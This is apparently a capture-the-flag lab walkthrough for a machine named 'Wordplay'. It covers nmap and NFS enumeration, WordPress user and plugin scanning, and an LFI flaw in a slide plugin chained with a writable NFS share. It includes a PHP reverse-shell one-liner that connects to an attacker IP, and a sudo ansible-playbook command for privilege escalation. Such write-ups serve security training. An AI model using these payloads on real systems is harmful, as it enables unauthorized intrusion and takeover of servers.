# 🟢 Wordplay

### <mark style="color:red;">Challenge</mark>

<figure><img src="../../../.gitbook/assets/image (340).png" alt=""><figcaption></figcaption></figure>

***

### <mark style="color:green;">Enumeration</mark>

#### <mark style="color:yellow;">1. Nmap scanning</mark>

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-23 09:57 -0500
Nmap scan report for 10.1.243.225
Host is up (0.24s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.2 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.66 ((Ubuntu))
|_http-generator: WordPress 6.9.4
|_http-title: The Wired
|_http-server-header: Apache/2.4.66 (Ubuntu)
111/tcp  open  rpcbind 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      37071/tcp   mountd
|   100005  1,2,3      47258/udp   mountd
|   100005  1,2,3      56609/udp6  mountd
|   100005  1,2,3      59229/tcp6  mountd
|   100021  1,3,4      32969/tcp6  nlockmgr
|   100021  1,3,4      39719/tcp   nlockmgr
|   100021  1,3,4      42805/udp   nlockmgr
|   100021  1,3,4      58036/udp6  nlockmgr
|   100024  1          35498/udp   status
|   100024  1          46955/tcp6  status
|   100024  1          51783/tcp   status
|   100024  1          58118/udp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
2049/tcp open  nfs_acl 3 (RPC #100227)
Aggressive OS guesses: HP P2000 G3 NAS device (93%), Linux 2.6.32 - 3.13 (93%), OpenWrt Kamikaze 7.09 (Linux 2.6.22) (91%), Android 10 - 12 (Linux 4.14 - 4.19) (91%), Linux 3.2 - 4.14 (91%), Linux 4.15 - 5.19 (91%), Asus RT-AC66U router (Linux 2.6) (90%), Asus RT-N16 WAP (Linux 2.6) (90%), Asus RT-N66U WAP (Linux 2.6) (90%), Tomato 1.28 (Linux 2.6.22) (90%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 3 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 587/tcp)
HOP RTT       ADDRESS
1   242.04 ms 10.200.0.1
2   ...
3   243.97 ms 10.1.243.225

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 31.90 seconds

```

#### <mark style="color:yellow;">2. Enumerating Website</mark>

<figure><img src="../../../.gitbook/assets/image (341).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (342).png" alt=""><figcaption></figcaption></figure>

i clicked Hello world and it gave me unknown host let's put host and lab ip in `/etc/hosts`

<figure><img src="../../../.gitbook/assets/image (343).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">3. Enumerating RPCBind + NFS</mark>

I stopped working on web enumeration and looked into other 2 services `RPCBind` and `nfs`

I looked into hacktricks for information about this services and how to approach this services

```
showmount -e 10.1.243.225
```

<figure><img src="../../../.gitbook/assets/image (345).png" alt=""><figcaption></figcaption></figure>

it shows which folder is available to mount.

that wild card means any client on the network can mount this share without IP-based restrictions.

```
nmap -p 111,2049 --script nfs-ls,nfs-statfs,nfs-showmount 10.1.243.225
```

<figure><img src="../../../.gitbook/assets/image (346).png" alt=""><figcaption></figcaption></figure>

create directory for mounting

```
mkdir /mnt/nfs
```

```
mount -t nfs 10.1.243.225:/var/nfs/documents /mnt/nfs
```

<figure><img src="../../../.gitbook/assets/image (347).png" alt=""><figcaption></figcaption></figure>

copy all the files to read it

there's nothing in that pdf but we can write in those folder but for now it is for no use

#### <mark style="color:yellow;">4. wordpress enumeration</mark>

I had wp-scan running but didn't bother to look at the output

```
wpscan --url http://lklinux1.local/ --enumerate u
```

<figure><img src="../../../.gitbook/assets/image (348).png" alt=""><figcaption></figcaption></figure>

got login page via feroxbuster but we can also use hacktricks guide to find pages

<figure><img src="../../../.gitbook/assets/image (349).png" alt=""><figcaption></figcaption></figure>

but we need password

I am already running plugin detection because it takes lot of time to complete

<figure><img src="../../../.gitbook/assets/image (350).png" alt=""><figcaption></figcaption></figure>

got the vulnerability

and also got bruteforce login

<figure><img src="../../../.gitbook/assets/image (351).png" alt=""><figcaption></figcaption></figure>

#### <mark style="color:yellow;">5. post slide plugin exploitation</mark>

{% embed url="https://wpscan.com/vulnerability/eb0424cc-e60c-44a5-aa24-cd1fe042b27a/" %}

login with user `john` and password `john`&#x20;

it is an LFI vulnerability and can be used as RCE and it needs `php` file to work from what i learned

<figure><img src="../../../.gitbook/assets/image (352).png" alt=""><figcaption></figcaption></figure>

looks like it is processed but reponse gave internal error

<figure><img src="../../../.gitbook/assets/image (353).png" alt=""><figcaption></figcaption></figure>

### <mark style="color:green;">Intial Access</mark>

#### <mark style="color:yellow;">1. Chaining NFS with Post slide vulnerability</mark>

make a php rce

```
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/<IP_ADDRESS>/4444 0>&1'");?>
```

and put it mounted nfs and with execute permission

<figure><img src="../../../.gitbook/assets/image (354).png" alt=""><figcaption></figcaption></figure>

have netcat listener running before execution

<figure><img src="../../../.gitbook/assets/image (355).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (356).png" alt=""><figcaption></figcaption></figure>

### <mark style="color:green;">Linux Enumeration and Privilege escalation</mark>

ran linpeas:

<figure><img src="../../../.gitbook/assets/image (358).png" alt=""><figcaption></figcaption></figure>

gtfobins and hacktricks have all the information about this

<figure><img src="../../../.gitbook/assets/image (359).png" alt=""><figcaption></figcaption></figure>

it worked

let's see what else we can get

<figure><img src="../../../.gitbook/assets/image (360).png" alt=""><figcaption></figcaption></figure>

got ssh key

<figure><img src="../../../.gitbook/assets/image (361).png" alt=""><figcaption></figcaption></figure>

### <mark style="color:green;">Towards root</mark>

<figure><img src="../../../.gitbook/assets/image (362).png" alt=""><figcaption></figcaption></figure>

```
echo '[{hosts: localhost, tasks: [shell: /bin/bash -c whoami > /home/martin/root.txt]}]' > priv
```

```
sudo ansible-playbook priv
```

<figure><img src="../../../.gitbook/assets/image (363).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (364).png" alt=""><figcaption></figcaption></figure>

